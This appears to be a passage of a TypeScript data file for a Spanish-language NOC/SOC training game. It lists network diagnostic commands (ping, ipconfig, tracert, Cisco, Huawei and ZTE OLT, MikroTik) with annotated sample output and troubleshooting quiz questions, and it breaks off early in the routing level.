// Contenido de estudio. Para agregar un comando, copia un bloque c(...) y cámbialo.
//
// c(nivel, equipo, comando, para qué sirve, situación que se le pide al jugador, cuándo usarlo,
//   salida, [pregunta, respuesta correcta, incorrecta, incorrecta, por qué], opciones)
//
// En la salida, cada línea puede llevar una explicación después de " ## ".
// Si la línea empieza con "!", es la que demuestra el problema (máximo una por salida).

export type Linea = { texto: string; nota?: string; clave?: boolean }
export type IdEquipo = 'pc' | 'ps' | 'r1' | 'sw1' | 'olt' | 'zte' | 'mk' | 'linux' | 'siem' | 'ws'
export type Comando = {
  id: string
  nivel: number
  equipo: IdEquipo
  cmd: string
  sirve: string
  pide: string
  cuando: string
  salida: Linea[]
  pregunta: string
  correcta: string
  malas: string[]
  porque: string
  cambio: boolean
}

export const EQUIPOS: Record<IdEquipo, { nombre: string; prompt: string }> = {
  pc: { nombre: 'Tu PC (CMD)', prompt: 'C:\\>' },
  ps: { nombre: 'Windows (PowerShell)', prompt: 'PS C:\\>' },
  r1: { nombre: 'Router Cisco R1', prompt: 'R1#' },
  sw1: { nombre: 'Switch Cisco SW1', prompt: 'SW1#' },
  olt: { nombre: 'OLT Huawei', prompt: 'OLT(config)#' },
  zte: { nombre: 'OLT ZTE', prompt: 'OLT-ZTE#' },
  mk: { nombre: 'MikroTik MK1', prompt: '[admin@MK1] >' },
  linux: { nombre: 'Servidor Linux', prompt: 'analista@srv:~$' },
  siem: { nombre: 'SIEM (Splunk)', prompt: 'buscar>' },
  ws: { nombre: 'Wireshark (filtro)', prompt: 'filtro>' },
}

export const NIVELES = [
  { n: 1, area: 'NOC', nombre: 'Tu PC y la red', resumen: 'IP, puertos y diagnóstico desde tu computadora' },
  { n: 2, area: 'NOC', nombre: 'Switches y fibra', resumen: 'Cisco, VLAN, OLT Huawei y ZTE, MikroTik' },
  { n: 3, area: 'NOC', nombre: 'Rutas y servidores', resumen: 'OSPF, BGP, VPN, Linux y monitoreo' },
  { n: 4, area: 'SOC', nombre: 'Primeras huellas', resumen: 'Accesos, usuarios, procesos y correo falso' },
  { n: 5, area: 'SOC', nombre: 'Tráfico y registros', resumen: 'Capturas, Wireshark, SIEM y firewall' },
  { n: 6, area: 'SOC', nombre: 'Caza y respuesta', resumen: 'Movimiento lateral, ransomware y contención' },
]

export function leerSalida(texto: string): Linea[] {
  return texto
    .replace(/^\n|\s+$/g, '')
    .split('\n')
    .map((l) => {
      const clave = l.startsWith('!')
      const [t, nota] = (clave ? l.slice(1) : l).split(' ## ')
      return { texto: t, nota, clave }
    })
}

const r = String.raw

function c(
  nivel: number,
  equipo: IdEquipo,
  cmd: string,
  sirve: string,
  pide: string,
  cuando: string,
  salida: string,
  q: [string, string, string, string, string],
  op: { cambio?: boolean } = {},
): Comando {
  return {
    id: `${equipo}:${cmd}`,
    nivel, equipo, cmd, sirve, pide, cuando,
    salida: leerSalida(salida),
    pregunta: q[0], correcta: q[1], malas: [q[2], q[3]], porque: q[4],
    cambio: !!op.cambio,
  }
}

export const COMANDOS: Comando[] = [
  // ───────────── NIVEL 1 · Tu PC y la red ─────────────
  c(1, 'pc', 'ping 8.8.8.8', 'Comprueba si hay salida a internet y cuánto demora', 'Un cliente dice que no tiene internet. Prueba si responde 8.8.8.8.', 'Es la primera prueba ante cualquier queja de "no hay internet".', r`
Respuesta desde 8.8.8.8: bytes=32 tiempo=21ms TTL=117 ## Llegó y volvió en 21 ms. Hay salida a internet.
Respuesta desde 8.8.8.8: bytes=32 tiempo=20ms TTL=117 ## Tiempo parecido al anterior: enlace estable.
Tiempo de espera agotado para esta solicitud. ## Este paquete se perdió. Uno solo aún no prueba nada.
Respuesta desde 8.8.8.8: bytes=32 tiempo=22ms TTL=117
!    Paquetes: enviados = 4, recibidos = 3, perdidos = 1 (25% perdidos), ## Hay pérdida del 25%. Con 4 paquetes es poca muestra: repite con más.
    Mínimo = 20ms, Máximo = 22ms, Media = 21ms ## La latencia es buena; el problema sería la pérdida.`,
    ['Se perdió 1 de 4 paquetes. ¿Qué haces?', 'Repetir con más paquetes (ping -n 50) para confirmar la pérdida', 'Enviar un técnico a la casa', 'Reiniciar el router principal', 'Cuatro paquetes son poca muestra. Primero confirmas con más datos y luego decides.']),
  c(1, 'pc', 'ping 192.168.1.1', 'Comprueba si llegas a tu propio router', 'No hay internet. Prueba si tu PC llega a la puerta de enlace 192.168.1.1.', 'Cuando falla el ping a internet y quieres saber si el corte está dentro o fuera de la casa.', r`
!Respuesta desde 192.168.1.25: Host de destino inaccesible. ## Responde tu propia PC (.25), no el router. Significa "no lo encuentro en la red local".
Respuesta desde 192.168.1.25: Host de destino inaccesible.
    Paquetes: enviados = 4, recibidos = 4, perdidos = 0 (0% perdidos), ## Cuidado: dice 0% perdidos, pero quien respondió fue tu PC avisando del error.`,
    ['Ni siquiera llegas a tu router. ¿Dónde buscas?', 'En la red local: cable, wifi o router apagado', 'En el proveedor de internet', 'En el servidor DNS', 'Si no llegas a tu puerta de enlace, el problema está antes de salir a internet.']),
  c(1, 'pc', 'ipconfig /all', 'Muestra tu IP, puerta de enlace, DNS, MAC y DHCP', 'Mira la configuración de red completa de la PC, con DNS y MAC.', 'Al empezar cualquier diagnóstico en una PC.', r`
Adaptador de Ethernet Ethernet:
   Dirección física. . . . . . . . . . . . : 3C-7C-3F-12-AB-90 ## La MAC: identifica a la tarjeta de red.
   DHCP habilitado . . . . . . . . . . . . : sí ## Debería recibir la IP automáticamente.
!   Dirección IPv4 de configuración automática: 169.254.33.10 ## 169.254.x.x: Windows se la inventó porque nadie le entregó una IP.
   Máscara de subred . . . . . . . . . . . : 255.255.0.0
   Puerta de enlace predeterminada . . . . : ## Vacía: sin puerta de enlace no hay salida.`,
    ['La IP es 169.254.33.10. ¿Qué falló?', 'El DHCP: la PC no recibió una IP', 'El DNS: no traduce los nombres', 'La velocidad contratada', '169.254.x.x aparece cuando la PC pide IP y nadie responde. Revisa cable, VLAN y servidor DHCP.']),
  c(1, 'pc', 'ipconfig /renew', 'Pide una IP nueva al servidor DHCP', 'La PC quedó con 169.254.x.x y ya corregiste el cable. Pide una IP nueva.', 'Después de corregir la causa de una IP 169.254.x.x.', r`
Configuración IP de Windows
!Se produjo un error mientras se renovaba la interfaz Ethernet: no se puede establecer contacto con el servidor DHCP. ## Tu PC preguntó y ningún servidor DHCP respondió.
La solicitud ha superado el tiempo de espera.`,
    ['No hay contacto con el DHCP y afecta a todo un piso. ¿Qué revisas?', 'La VLAN de esos puertos y el estado del servidor DHCP', 'La contraseña de cada usuario', 'El navegador de cada PC', 'Si falla todo un piso, busca lo que comparten: VLAN, switch o servidor DHCP.'], { cambio: true }),
  c(1, 'pc', 'ipconfig /flushdns', 'Borra los nombres que la PC tiene guardados', 'Una web cambió de servidor y solo esta PC abre la versión vieja. Vacía su caché DNS.', 'Cuando una web cambió de IP y una sola PC sigue yendo a la antigua.', r`
Configuración IP de Windows
Se vació correctamente la caché de resolución de DNS. ## Listo. La próxima vez preguntará de nuevo al DNS. No corta el servicio.`,
    ['Ya vaciaste la caché y todavía abre la web vieja. ¿Qué sigue?', 'Consultar el nombre con nslookup y ver qué IP entrega el DNS', 'Formatear la PC', 'Cambiar el cable de red', 'Si la caché local está limpia, falta comprobar qué responde el servidor DNS.'], { cambio: true }),
  c(1, 'pc', 'tracert -d 8.8.8.8', 'Muestra cada salto del camino hasta un destino', 'Averigua en qué salto se corta el camino a 8.8.8.8, sin resolver nombres.', 'Cuando el ping falla o va lento y quieres ubicar el tramo.', r`
  1    <1 ms    <1 ms    <1 ms  192.168.1.1 ## Tu router: la red local está bien.
  2     4 ms     3 ms     4 ms  100.64.0.1 ## Primer equipo del proveedor (CGNAT).
  3     5 ms     5 ms     6 ms  10.10.1.1 ## Red interna del proveedor.
!  4     *        *        *     Tiempo de espera agotado para esta solicitud. ## Desde aquí ya nadie responde hasta el final: el corte está después del salto 3.
  5     *        *        *     Tiempo de espera agotado para esta solicitud.
  6     *        *        *     Tiempo de espera agotado para esta solicitud.`,
    ['Desde el salto 4 nada responde y el destino tampoco. ¿Qué concluyes?', 'El problema está después del salto 3; revisar ese tramo', 'La PC del cliente está dañada', 'Todo está normal, los asteriscos nunca importan', 'Asteriscos en un salto intermedio pueden ser normales, pero si el destino tampoco responde, marcan dónde se corta.']),
  c(1, 'pc', 'nslookup google.com', 'Pregunta al DNS qué IP tiene un nombre', 'Hay ping a 8.8.8.8 pero no abren las páginas. Consulta el nombre google.com.', 'Hay internet por IP, pero no cargan las páginas.', r`
DNS request timed out.
    timeout was 2 seconds.
Servidor:  UnKnown ## No se pudo saber el nombre del servidor DNS.
Address:  192.168.1.1 ## Este es el DNS que está usando la PC.
!*** Se agotó el tiempo de espera de la solicitud a UnKnown ## El DNS configurado no contesta: no puede traducir nombres.`,
    ['El ping a 8.8.8.8 funciona, pero el DNS no contesta. ¿Cuál es tu siguiente prueba?', 'Repetir la consulta usando otro DNS, como 8.8.8.8', 'Cambiar la fibra', 'Reiniciar la PC del cliente varias veces', 'Si con otro DNS sí responde, demuestras que la falla es del DNS configurado.']),
  c(1, 'pc', 'nslookup google.com 8.8.8.8', 'Hace la consulta a un DNS que tú eliges', 'El DNS local no responde. Consulta google.com directamente al servidor 8.8.8.8.', 'Para comprobar si la falla es del DNS configurado o de la red.', r`
Servidor:  dns.google
Address:  8.8.8.8 ## Le preguntaste a este servidor, no al tuyo.
Respuesta no autoritativa: ## Normal: la respuesta sale de una copia guardada.
Nombre:  google.com
Address:  142.250.78.14 ## Tradujo bien. La red funciona; falla tu DNS habitual.`,
    ['Con 8.8.8.8 sí responde y con tu DNS no. ¿Qué haces?', 'Reportar la caída del DNS local y usar otro mientras tanto', 'Reportar un corte de fibra', 'Cerrar el ticket porque ya respondió', 'La prueba aisló la falla: el servicio DNS habitual está caído.']),
  c(1, 'pc', 'arp -a', 'Relaciona las IP de tu red local con sus MAC', 'Mira qué MAC tiene cada IP de tu red local.', 'Sospechas de IP duplicada o de alguien que suplanta al router.', r`
Interfaz: 192.168.1.25 --- 0xb
  Dirección de Internet    Dirección física      Tipo
  192.168.1.1              3c-7c-3f-12-ab-90     dinámico ## La puerta de enlace.
  192.168.1.20             a4-5e-60-11-22-33     dinámico
!  192.168.1.77             3c-7c-3f-12-ab-90     dinámico ## Misma MAC que la puerta de enlace: posible suplantación (ARP spoofing).`,
    ['El equipo .77 y el router tienen la misma MAC. ¿Qué haces?', 'Guardar la evidencia y ubicar ese equipo en el switch para verificarlo', 'Ignorarlo, siempre es normal', 'Cambiar el DNS', 'Puede ser legítimo (un equipo con dos IP) o un ataque. Primero ubicas y verificas.']),
  c(1, 'pc', 'netstat -ano', 'Lista conexiones y puertos con el programa que los usa', 'Lista todas las conexiones con números y con el PID de cada proceso.', 'Quieres saber qué programa usa un puerto o con quién habla la PC.', r`
  Proto  Dirección local        Dirección remota       Estado         PID
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING      1124 ## LISTENING: esperando conexiones. 3389 es Escritorio remoto.
  TCP    192.168.1.25:50122     142.250.78.14:443      ESTABLISHED    8840 ## Navegación web normal por HTTPS.
!  TCP    192.168.1.25:50190     203.0.113.66:4444      ESTABLISHED    6612 ## Conexión abierta a un puerto poco común. Averigua qué programa es el PID 6612.`,
    ['Hay una conexión al puerto 4444 de una IP desconocida. ¿Cómo sigues?', 'Buscar qué programa es el PID 6612 y avisar a seguridad', 'Desinstalar el navegador', 'Nada: ESTABLISHED significa que es seguro', 'ESTABLISHED solo dice que está abierta. El PID te lleva al programa responsable.']),
  c(1, 'ps', 'Test-NetConnection 10.0.0.5 -Port 443', 'Comprueba si un puerto está abierto', 'El servidor 10.0.0.5 responde ping, pero su web no abre. Prueba el puerto 443.', 'El servidor responde ping, pero la aplicación no.', r`
ComputerName     : 10.0.0.5
RemoteAddress    : 10.0.0.5
RemotePort       : 443
PingSucceeded    : True ## El servidor está encendido y hay ruta.
!TcpTestSucceeded : False ## El puerto no acepta conexiones: servicio caído o firewall.`,
    ['Ping sí, puerto 443 no. ¿Qué revisas?', 'Si el servicio web está activo y si el firewall lo bloquea', 'El cable de red del servidor', 'La máscara de red del cliente', 'El ping prueba la capa 3. Si el puerto falla, mira capa 4 y la aplicación.']),
  c(1, 'pc', 'route print', 'Muestra por dónde sale el tráfico de la PC', 'Mira la tabla de rutas de la PC.', 'La PC tiene dos redes o una VPN y sale por donde no debe.', r`
Destino de red        Máscara de red   Puerta de enlace   Interfaz       Métrica
!          0.0.0.0          0.0.0.0       10.8.0.1        10.8.0.6            5 ## Ruta por defecto por la VPN y con la métrica más baja: todo sale por ahí.
          0.0.0.0          0.0.0.0    192.168.1.1    192.168.1.25           25 ## La salida normal existe, pero pierde: 25 es peor que 5.
      192.168.1.0    255.255.255.0      En vínculo    192.168.1.25          281 ## Tu red local, conectada directamente.`,
    ['Con la VPN encendida internet va lento. ¿Qué muestra la tabla?', 'Todo el tráfico sale por la VPN porque tiene menor métrica', 'El cable está dañado', 'No hay ninguna salida a internet', 'Entre dos rutas iguales gana la métrica más baja.']),
  c(1, 'pc', 'netsh wlan show interfaces', 'Muestra la señal, el canal y la velocidad del wifi', 'El cliente se queja de lentitud por wifi. Mira la calidad de su conexión inalámbrica.', 'Hay quejas de lentitud y el cliente usa wifi.', r`
    SSID                   : CASA_5G
    Tipo de radio          : 802.11n
    Canal                  : 6 ## Canal 6: banda de 2.4 GHz, la más congestionada.
    Velocidad de recepción (Mbps) : 13 ## Bajísima, consecuencia de la mala señal.
!    Señal                  : 28% ## Señal muy débil: está lejos o con paredes de por medio.`,
    ['La señal es 28%. ¿Qué pides antes de enviar a alguien?', 'Que pruebe con cable o al lado del router', 'Que cambie de proveedor', 'Que borre el historial del navegador', 'Si con cable va bien, la falla es el wifi de la casa y no tu red.']),
  c(1, 'pc', 'curl -I https://portal.lab', 'Pide solo la cabecera de una web para ver su estado', 'La web https://portal.lab muestra error. Pide solo sus cabeceras.', 'Quieres saber si la web responde y con qué código.', r`
!HTTP/1.1 502 Bad Gateway ## 5xx es error del servidor. 502: el intermediario está vivo, pero la aplicación de atrás no contesta.
Server: nginx/1.24.0 ## Quien respondió fue nginx, así que la red y nginx funcionan.
Content-Type: text/html`,
    ['Responde 502. ¿A quién le corresponde?', 'Al equipo del servidor: la aplicación detrás de nginx no responde', 'A la cuadrilla de fibra', 'Al usuario: escribió mal la clave', '2xx bien, 3xx redirige, 4xx error de la petición, 5xx error del servidor.']),

  // ───────────── NIVEL 2 · Switches y fibra ─────────────
  c(2, 'r1', 'show ip interface brief', 'Resume los puertos con su IP y estado', 'Acabas de entrar a R1. Mira el resumen de puertos e IP.', 'Es lo primero que escribes al entrar a un router.', r`
Interface              IP-Address      OK? Method Status                Protocol
GigabitEthernet0/0     10.10.1.1       YES NVRAM  up                    up ## up/up: funciona.
!GigabitEthernet0/1     203.0.113.2     YES NVRAM  down                  down ## down/down: sin señal. Cable, módulo o el otro extremo.
GigabitEthernet0/2     10.20.1.2       YES NVRAM  administratively down down ## Alguien lo apagó con shutdown. No es una avería.
GigabitEthernet0/3     unassigned      YES unset  up                    up ## Sin IP, pero activo.`,
    ['Gi0/1 está down/down. ¿Qué revisas primero?', 'Lo físico: cable, módulo y el equipo del otro lado', 'La tabla BGP', 'Escribir "no shutdown"', '"no shutdown" sirve para administratively down. down/down es falta de señal.']),
  c(2, 'r1', 'show interfaces Gi0/1', 'Detalla un puerto: carga, errores y velocidad', 'El enlace de Gi0/1 está lento. Mira sus contadores.', 'Un puerto está up, pero hay lentitud o pérdida.', r`
GigabitEthernet0/1 is up, line protocol is up ## Está activo: el problema es de calidad o de carga.
  Description: ENLACE-PROVEEDOR
  MTU 1500 bytes, BW 100000 Kbit/sec, DLY 100 usec, ## Capacidad: 100 Mbps.
!     reliability 255/255, txload 45/255, rxload 250/255 ## Recepción 250 de 255: 98% lleno. Está saturado.
  Full-duplex, 100Mb/s ## Correcto: envía y recibe a la vez.
  5 minute input rate 98500000 bits/sec, 9200 packets/sec ## 98.5 Mbps en un enlace de 100.
     0 input errors, 0 CRC, 0 frame, 0 overrun, 0 ignored ## Sin errores: el cable está bien.`,
    ['Sin errores CRC, pero rxload 250/255. ¿Qué pasa?', 'El enlace está saturado: identificar el consumo y escalar', 'El cable está roto', 'El puerto está apagado', 'CRC en cero descarta el cable. La carga cerca de 255 indica enlace lleno.']),
  c(2, 'sw1', 'show interfaces status', 'Muestra el estado de todos los puertos del switch', 'Una oficina se quedó sin red. Mira el estado de los puertos de SW1.', 'Un equipo conectado al switch no tiene red.', r`
Port      Name       Status       Vlan   Duplex  Speed Type
Gi0/1     Router     connected    trunk  a-full a-1000 10/100/1000BaseTX ## Troncal activo a 1000.
!Gi0/5     Oficina    err-disabled 20       auto   auto 10/100/1000BaseTX ## El switch lo bloqueó por protección.
Gi0/6                notconnect   1        auto   auto 10/100/1000BaseTX ## Nada conectado o equipo apagado.
Gi0/7     Camara     disabled     30       auto   auto 10/100/1000BaseTX ## Apagado a mano con shutdown.`,
    ['Gi0/5 está err-disabled. ¿Qué haces primero?', 'Buscar la causa del bloqueo antes de reactivarlo', 'Hacer shutdown y no shutdown de inmediato', 'Cambiar el switch', 'Si lo reactivas sin corregir la causa, se bloqueará otra vez o causarás un bucle.']),
  c(2, 'sw1', 'show vlan brief', 'Muestra las VLAN y qué puertos tiene cada una', 'La PC de Gi0/6 debería estar en la VLAN 20. Comprueba las VLAN.', 'Un equipo está conectado, pero no llega a su red.', r`
VLAN Name          Status    Ports
!1    default       active    Gi0/6 ## La PC quedó en la VLAN 1, no en la 20.
20   OFICINA       active    Gi0/5
30   CAMARAS       active    Gi0/7`,
    ['Gi0/6 está en la VLAN 1 y debe ir en la 20. ¿Cuál es la solución?', 'En el puerto: switchport access vlan 20', 'Borrar la VLAN 1', 'Cambiar la IP del router', 'El puerto se asigna a su VLAN desde la configuración de la interfaz.']),
  c(2, 'sw1', 'show interfaces trunk', 'Muestra qué VLAN pasan por los enlaces troncales', 'Las cámaras (VLAN 30) no salen del switch. Revisa el troncal.', 'Una VLAN funciona dentro del switch, pero no hacia afuera.', r`
Port      Mode     Encapsulation  Status     Native vlan
Gi0/1     on       802.1q         trunking   1 ## El troncal está activo.
Port      Vlans allowed on trunk
!Gi0/1     1,20 ## Solo pasan la 1 y la 20. Falta la 30: por eso las cámaras no salen.`,
    ['Hay que permitir la VLAN 30. ¿Qué comando es seguro?', 'switchport trunk allowed vlan add 30', 'switchport trunk allowed vlan 30', 'no vlan 20', 'Sin "add" reemplazas la lista y dejas sin servicio a las demás VLAN.']),
  c(2, 'sw1', 'show mac address-table', 'Dice en qué puerto está cada equipo', 'Tienes la MAC de un equipo sospechoso. Mira en qué puerto está.', 'Quieres ubicar físicamente un equipo.', r`
          Mac Address Table
Vlan    Mac Address       Type        Ports
  20    a45e.6011.2233    DYNAMIC     Gi0/5
!  30    3c7c.3f12.ab90    DYNAMIC     Gi0/1 ## Está detrás de Gi0/1, que es un troncal: el equipo está en otro switch.
  30    0011.2233.4455    DYNAMIC     Gi0/7`,
    ['La MAC sale por un puerto troncal. ¿Qué haces?', 'Entrar al switch vecino y repetir la búsqueda', 'Desconectar el troncal', 'Concluir que el equipo no existe', 'Por el troncal hay otro switch. Sigues la MAC salto a salto hasta un puerto de acceso.']),
  c(2, 'r1', 'show ip arp', 'Relaciona IP con MAC en el router', 'La cámara 10.30.1.10 no responde. Mira si el router conoce su MAC.', 'Tienes la IP y necesitas la MAC, o saber si el equipo responde.', r`
Protocol  Address          Age (min)  Hardware Addr   Type   Interface
Internet  10.10.1.1                -  0c11.6710.0001  ARPA   GigabitEthernet0/0 ## El guion indica que es la IP del propio router.
Internet  10.10.1.25               4  a45e.6011.2233  ARPA   GigabitEthernet0/0
!Internet  10.30.1.10               0  Incomplete      ARPA ## El router preguntó y nadie contestó: apagado o en otra VLAN.`,
    ['La cámara sale Incomplete. ¿Qué significa?', 'No responde en su red: revisar energía, cable y VLAN', 'Está funcionando, falta actualizar', 'Tiene un virus', 'Incomplete: se envió la pregunta ARP y no hubo respuesta.']),
  c(2, 'sw1', 'show logging', 'Muestra el historial de eventos del equipo', 'Un puerto se cayó hace unos minutos. Mira el historial del switch.', 'Necesitas saber qué pasó y a qué hora.', r`
Dec 22 13:58:07: %SYS-5-CONFIG_I: Configured from console by jperez ## Alguien cambió la configuración. Nivel 5: aviso.
Dec 22 14:01:43: %LINK-3-UPDOWN: Interface GigabitEthernet0/5, changed state to up ## Conectaron algo en Gi0/5.
!Dec 22 14:01:44: %PM-4-ERR_DISABLE: bpduguard error detected on Gi0/5, putting Gi0/5 in err-disable state ## Conectaron un switch donde solo van PC. La protección apagó el puerto.`,
    ['El registro dice bpduguard en Gi0/5. ¿Qué haces?', 'Pedir que retiren el switch que conectaron ahí y luego reactivar', 'Desactivar bpduguard en todos los puertos', 'Reiniciar SW1', 'bpduguard protege contra bucles. Se corrige la causa, no se quita la protección.']),
  c(2, 'sw1', 'show cdp neighbors', 'Muestra qué equipos Cisco están conectados', 'Averigua qué equipo Cisco está al otro lado de Gi0/1.', 'No hay plano y necesitas saber qué está conectado a qué.', r`
Device ID        Local Intrfce     Holdtme    Capability  Platform  Port ID
R1               Gig 0/1           142              R S I  ISR4331   Gig 0/0/0 ## Por mi Gi0/1 está R1, en su puerto Gi0/0/0.
SW2              Gig 0/2           155              S I    WS-C2960  Gig 0/24 ## Capability S: es un switch.`,
    ['No aparece un equipo Huawei que sí está conectado. ¿Por qué?', 'CDP es de Cisco; prueba show lldp neighbors', 'El cable está roto', 'El switch está infectado', 'LLDP es el estándar abierto que entienden varias marcas.']),
  c(2, 'sw1', 'show spanning-tree vlan 20', 'Muestra qué puertos se bloquean para evitar bucles', 'Revisa el estado de spanning tree en la VLAN 20.', 'Hay lentitud general o sospecha de bucle.', r`
VLAN0020
  Spanning tree enabled protocol rstp
  Root ID    Address     0c11.6710.0001 ## El switch que manda en esta VLAN.
Interface           Role Sts Cost      Prio.Nbr Type
Gi0/1               Root FWD 4         128.1    P2p ## FWD: pasa tráfico.
Gi0/2               Altn BLK 4         128.2    P2p ## BLK: bloqueado a propósito. Es el respaldo.`,
    ['Gi0/2 está en BLK. ¿Es una falla?', 'No: es el enlace de respaldo, bloqueado para evitar un bucle', 'Sí: hay que forzarlo a FWD', 'Sí: cambiar el cable', 'Si forzaras los dos enlaces, crearías un bucle y caería la red.']),
  c(2, 'sw1', 'copy running-config startup-config', 'Guarda la configuración actual', 'Hiciste un cambio autorizado y funciona. Guárdalo para que resista un reinicio.', 'Al terminar un cambio que ya comprobaste.', r`
Destination filename [startup-config]? ## Presiona Enter para aceptar.
Building configuration...
[OK] ## Guardado. Sin esto, el cambio se pierde al reiniciar.`,
    ['¿Cuándo guardas la configuración?', 'Después de comprobar que el cambio funciona', 'Antes de probar el cambio', 'Nunca, se guarda sola', 'Si algo sale mal y no guardaste, un reinicio recupera la versión anterior.'], { cambio: true }),
  c(2, 'olt', 'display ont info summary 0/1/3', 'Resume todos los clientes de un puerto de fibra', 'Hay varios reclamos del mismo barrio. Mira todo el puerto 0/1/3.', 'Reclama más de un cliente de la misma zona.', r`
!In port 0/1/3, the total of ONTs are: 64, online: 0 ## Los 64 clientes están caídos. La falla es compartida.
ONT  Run     Last                Last                Last
ID   State   UpTime              DownTime            DownCause
1    offline 2026-12-01 08:10:02 2026-12-22 14:03:11 LOS ## LOS: la OLT dejó de recibir luz.
2    offline 2026-12-20 11:02:10 2026-12-22 14:03:11 LOS ## La misma hora exacta: es una sola falla.
3    offline 2026-11-15 19:22:31 2026-12-22 14:03:11 LOS`,
    ['Todos offline, a la misma hora y con LOS. ¿Qué haces?', 'Ticket masivo y cuadrilla: corte de fibra troncal', 'Llamar cliente por cliente para que reinicien', 'Reiniciar toda la OLT', 'Misma hora y LOS en todos apunta a la fibra que comparten.']),
  c(2, 'olt', 'display ont info 0 1 3 5', 'Muestra el estado de un cliente de fibra', 'Un solo cliente no tiene servicio: tarjeta 1, puerto 3, cliente 5 (chasis 0).', 'Reclama un solo cliente.', r`
F/S/P                : 0/1/3 ## Chasis / tarjeta / puerto.
ONT-ID               : 5
Control flag         : active ## Está habilitado: no está suspendido.
Run state            : offline ## Ahora mismo está desconectado.
Match state          : initial ## Normal cuando está offline.
!Last down cause      : dying-gasp ## Su último aviso fue "me quedo sin corriente".
Last down time       : 22-12-2026 14:03:11`,
    ['Offline con dying-gasp. ¿Qué haces?', 'Llamar al cliente: enchufe, adaptador y luz en la casa', 'Enviar cuadrilla a buscar un corte de fibra', 'Borrar la ONT y crearla de nuevo', 'dying-gasp es falta de energía, no falla de fibra.']),
  c(2, 'olt', 'display ont optical-info 3 5', 'Mide la potencia de luz del cliente', 'Ya estás en la tarjeta 1. Mide la potencia del cliente 5 en el puerto 3.', 'El cliente está online, pero tiene cortes o lentitud.', r`
!Rx optical power(dBm)                  : -28.60 ## Llega muy poca luz. Lo normal es de -15 a -25.
Tx optical power(dBm)                  : 2.31 ## La ONT transmite bien.
Laser bias current(mA)                 : 12
Temperature(C)                         : 44 ## Temperatura normal.
Voltage(V)                             : 3.280 ## Cerca de 3.3: correcto.
OLT Rx ONT optical power(dBm)          : -29.90 ## De subida también llega débil.`,
    ['La ONT recibe -28.6 dBm. ¿Qué haces?', 'Enviar técnico: señal muy débil por doblez, conector o empalme', 'Nada, está en rango', 'Cambiar la clave del wifi', 'Más cerca de cero es mejor. Por debajo de -27 hay cortes y lentitud.']),
  c(2, 'olt', 'display ont autofind all', 'Lista las ONT conectadas que nadie registró', 'El técnico instaló una ONT nueva. Búscala entre las no registradas.', 'En una instalación o cambio de equipo.', r`
Number              : 1
F/S/P               : 0/1/3 ## Puerto por donde apareció.
Ont SN              : 48575443A1B2C3D9 ## Compárala con la que dicta el técnico.
VendorID            : HWTC
Ont EquipmentID     : HG8245H ## Modelo: define el perfil a usar.
Ont autofind time   : 2026-12-22 15:10:22`,
    ['Aparece una ONT nueva. ¿Qué haces antes de registrarla?', 'Comparar el número de serie con el que reporta el técnico', 'Registrarla con cualquier perfil', 'Borrar las demás del puerto', 'Registrar la serie equivocada le daría servicio a otra persona.']),
  c(2, 'olt', 'display service-port port 0/1/3 ont 5', 'Muestra el servicio y la VLAN de un cliente', 'El cliente 5 del puerto 0/1/3 está online, pero no navega. Revisa su servicio.', 'La ONT está online, pero no hay internet.', r`
INDEX VLAN VLAN    PORT F/ S/ P  VPI  VCI  FLOW  FLOW  RX   TX   STATE
      ID   ATTR    TYPE                    TYPE  PARA
!  105  200 common  gpon 0/1 /3  5    1    vlan  200   10   10   up ## Está en la VLAN 200. Si su plan usa la 100, no navegará.`,
    ['El plan usa la VLAN 100 y aparece la 200. ¿Qué haces?', 'Pedir la corrección del service-port con autorización', 'Enviar técnico a cambiar la fibra', 'Pedir al cliente que espere 24 horas', 'El servicio está creado con otra VLAN. Es un error de configuración.']),
  c(2, 'zte', 'show gpon onu state gpon-olt_1/2/3', 'Lo mismo que el resumen de Huawei, pero en ZTE', 'Estás en una OLT ZTE. Mira el estado de los clientes del puerto 1/2/3.', 'Reclaman varios clientes y la OLT es ZTE.', r`
OnuIndex   Admin State  OMCC State  Phase State  Channel
1/2/3:1    enable       enable      working      1(GPON) ## working: funciona.
1/2/3:2    enable       enable      working      1(GPON)
!1/2/3:3    enable       disable     LOS          1(GPON) ## Solo este perdió la luz: su cable o conector.`,
    ['Solo el cliente 3 está en LOS. ¿Dónde está la falla?', 'En su acometida: enviar técnico a esa casa', 'En la fibra troncal', 'En el proveedor de internet', 'Si sus vecinos funcionan, lo compartido está bien.']),
  c(2, 'mk', '/interface print', 'Lista los puertos de un MikroTik y su estado', 'Entraste a un MikroTik. Mira sus interfaces.', 'Al empezar a revisar un MikroTik.', r`
Flags: D - DYNAMIC; X - DISABLED; R - RUNNING; S - SLAVE
 #     NAME      TYPE    ACTUAL-MTU
 0  R  ether1    ether         1500 ## R: funcionando.
!1     ether2    ether         1500 ## Sin R: habilitado, pero sin cable o con el otro lado apagado.
 2  X  ether3    ether         1500 ## X: alguien lo deshabilitó.`,
    ['ether2 no tiene ninguna marca. ¿Qué significa?', 'Está habilitado, pero sin conexión física', 'Está deshabilitado por un administrador', 'Funciona perfectamente', 'R funciona, X deshabilitado, y sin marca no hay enlace.']),
  c(2, 'mk', '/log print', 'Muestra el historial de un MikroTik', 'Un cliente PPPoE no conecta. Mira el registro del MikroTik.', 'Un cliente PPPoE no levanta sesión.', r`
14:20:11 pppoe,info PPPoE connection established from 3C:7C:3F:12:AB:90 ## El equipo del cliente sí llega: cable y VLAN están bien.
!14:20:12 pppoe,ppp,error <pppoe-cliente5>: user cliente5 authentication failed ## Usuario o clave incorrectos, o cuenta suspendida.
14:20:12 pppoe,ppp,info <pppoe-cliente5>: terminating...`,
    ['authentication failed. ¿Qué haces?', 'Verificar usuario, clave y si el servicio está suspendido', 'Enviar técnico por corte de fibra', 'Reiniciar el MikroTik', 'Si llegó a autenticarse, el camino físico funciona.']),

  // ───────────── NIVEL 3 · Rutas y servidores ─────────────
  c(3, 'r1', 'show ip route', 'Muestra a qué redes sabe llegar el router', 'Los clientes no salen a internet. Mira la tabla de rutas de R1.', 'Los puertos están bien, pero no se llega a un destino.', r`
!Gateway of last resort is not set ## No hay ruta por defecto: el router no sabe salir a internet.
C     10.10.1.0/24 is directly connected, GigabitEthernet0/0 ## C: conectada directamente.
O     10.50.0.0/16 [110/20] via 10.20.1.1, 1d04h, GigabitEthernet0/2 ## O: aprendida por OSPF. 110 es la confianza, 20 el costo.
S     10.60.0.0/16 [1/0] via 10.10.1.254 ## S: estática, escrita a mano.`,
